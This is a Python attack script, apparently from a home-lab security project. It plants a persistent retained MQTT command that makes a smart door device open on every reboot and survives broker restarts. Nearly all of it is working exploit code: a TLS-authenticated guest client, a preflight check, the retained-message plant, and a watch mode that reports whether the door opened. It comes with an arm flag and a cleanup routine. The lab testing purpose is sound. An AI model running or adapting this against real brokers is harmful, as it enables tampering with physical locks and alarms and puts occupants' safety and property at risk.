#!/usr/bin/env python3
"""retained_command_poison.py — LAB USE ONLY. attack3 (integrity), persistence.

Finding: a guest may publish to smarthome/door/position, and nothing gates the
MQTT RETAIN flag — the broker's retain_available is default-true and dynsec has
no retain-specific ACL (infrastructure/raspberry-pi/mosquitto/config/
mosquitto.conf, scripts/dynsec-bootstrap.sh). So a guest can publish a *retained*
command. The door device re-subscribes to door/position on every (re)connect
(firmware/esp32-clients/src/devices/door.cpp), and the broker replays the
retained message on subscribe — so the door auto-executes the planted command on
every reboot.

With persistence=true in mosquitto.conf, the retained message is written to disk,
so the poison survives a BROKER restart as well as device reboots, and outlives
the attacker's session. If the planted command is OPEN and the door is LOCKED at
boot, the device enters OPEN_LOCKED and an armed alarm trips.

Honest limitation: guest may publish door/position but may NOT subscribe to it
(only door/info), so this tool cannot read the retained message back to confirm
the plant. Confirmation is indirect: with --watch it stays on door/info and
reports the EFFECT the next time the door device reconnects. (MQTT 3.1.1 also
cannot confirm publish authorization client-side.)

Safety: planting requires --arm. --cleanup clears the retained message (a
zero-length retained publish) and is the remediation/undo — run it when done.

Attacker model: authenticated guest, on-LAN, no TLS break, not admin — see
scripts/integrity/MODEL.md. Password: $MQTT_GUEST_PASSWORD or prompted; never stored.

Usage:
  python3 retained_command_poison.py --payload OPEN --arm [--watch]
  python3 retained_command_poison.py --cleanup          # clear it afterwards
"""

import argparse
import getpass
import json
import os
import ssl
import sys
import threading
import time
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP   = "192.168.0.16"
HOSTNAME    = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT        = 8883
USER        = "guest"
CA_FILE     = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC   = "smarthome/door/info"       # watch the effect here
PUB_TOPIC   = "smarthome/door/position"   # plant the retained command here
QOS         = 1
PUB_TIMEOUT = 5


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK, publish noted) ──
def preflight(password, sub_topic, pub_topic):
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        c.subscribe(sub_topic, qos=QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish/retain "
              f"authorization to {pub_topic}; guest cannot subscribe there to read "
              f"it back. Use --watch to observe the effect on the next reconnect.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── WATCH (observe the effect on door/info) ───────────────────────────────
def on_message(client, userdata, msg):
    ts = datetime.now().strftime("%H:%M:%S")
    try:
        d = json.loads(msg.payload.decode("utf-8", "replace"))
    except Exception:
        return
    if not isinstance(d, dict):
        return
    event = str(d.get("event", "?"))
    state = str(d.get("state", "?"))
    door = str(d.get("door", "?"))
    note = ""
    if event == "connected":
        note = "   <-- device reconnected: broker replays the retained command now"
    elif door == "OPEN":
        note = "   <-- door is OPEN (retained command likely took effect)"
    print(f"{ts}  door/info: event={event:<16} state={state}{note}",
          file=sys.stderr, flush=True)


# ── ACTIONS ───────────────────────────────────────────────────────────────
def publish_retained(c, payload):
    """payload=None clears the retained message (zero-length retained publish)."""
    info = c.publish(PUB_TOPIC, payload=payload, qos=QOS, retain=True)
    try:
        info.wait_for_publish(timeout=PUB_TIMEOUT)
        return info.is_published()
    except Exception:
        return False


# ── MAIN ────────────────────────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(description="attack3 integrity: plant a retained door command")
    p.add_argument("--payload", choices=["OPEN", "CLOSED"], default="OPEN",
                   help="retained command to plant (default OPEN)")
    p.add_argument("--arm", action="store_true", help="authorize planting (safety gate)")
    p.add_argument("--cleanup", action="store_true",
                   help="clear the retained command (remediation/undo); no --arm needed")
    p.add_argument("--watch", action="store_true",
                   help="after acting, stay on door/info and report the effect")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    password = get_password()

    action = "CLEANUP" if args.cleanup else f"PLANT retained {args.payload!r}"
    print("=" * 60, file=sys.stderr, flush=True)
    print(" attack3/integrity — retained command poison (persistence)", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Action : {action} on {PUB_TOPIC}", file=sys.stderr, flush=True)
    print("=" * 60, file=sys.stderr, flush=True)

    if not args.cleanup and not args.arm:
        print("[refused] planting a retained command persists across reboots and "
              "can auto-open the door; re-run with --arm (and --cleanup to undo).",
              file=sys.stderr, flush=True)
        sys.exit(2)

    if not preflight(password, SUB_TOPIC, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    c = make_client("", password)
    c.on_message = on_message
    c.connect(HOSTNAME, PORT, keepalive=60)
    c.subscribe(SUB_TOPIC, qos=QOS)
    c.loop_start()

    if args.cleanup:
        ok = publish_retained(c, None)
        print(f"[cleanup] zero-length retained publish to {PUB_TOPIC} "
              f"{'sent' if ok else 'NOT confirmed'}. Any retained command is cleared.",
              file=sys.stderr, flush=True)
    else:
        if args.payload == "OPEN":
            print("[WARNING] retained OPEN: on the next device boot, if the door is "
                  "LOCKED it enters OPEN_LOCKED and an armed alarm trips.",
                  file=sys.stderr, flush=True)
        ok = publish_retained(c, args.payload)
        print(f"[plant] retained {args.payload!r} to {PUB_TOPIC} "
              f"{'sent' if ok else 'NOT confirmed'}.", file=sys.stderr, flush=True)
        print("[plant] persists across device reboots AND broker restarts "
              "(persistence=true). Undo with: --cleanup", file=sys.stderr, flush=True)

    if args.watch:
        print("[watch] staying on door/info; reconnect the door device to see the "
              "effect. Ctrl+C to stop.", file=sys.stderr, flush=True)
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[!] Stopping watch.", file=sys.stderr, flush=True)

    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass
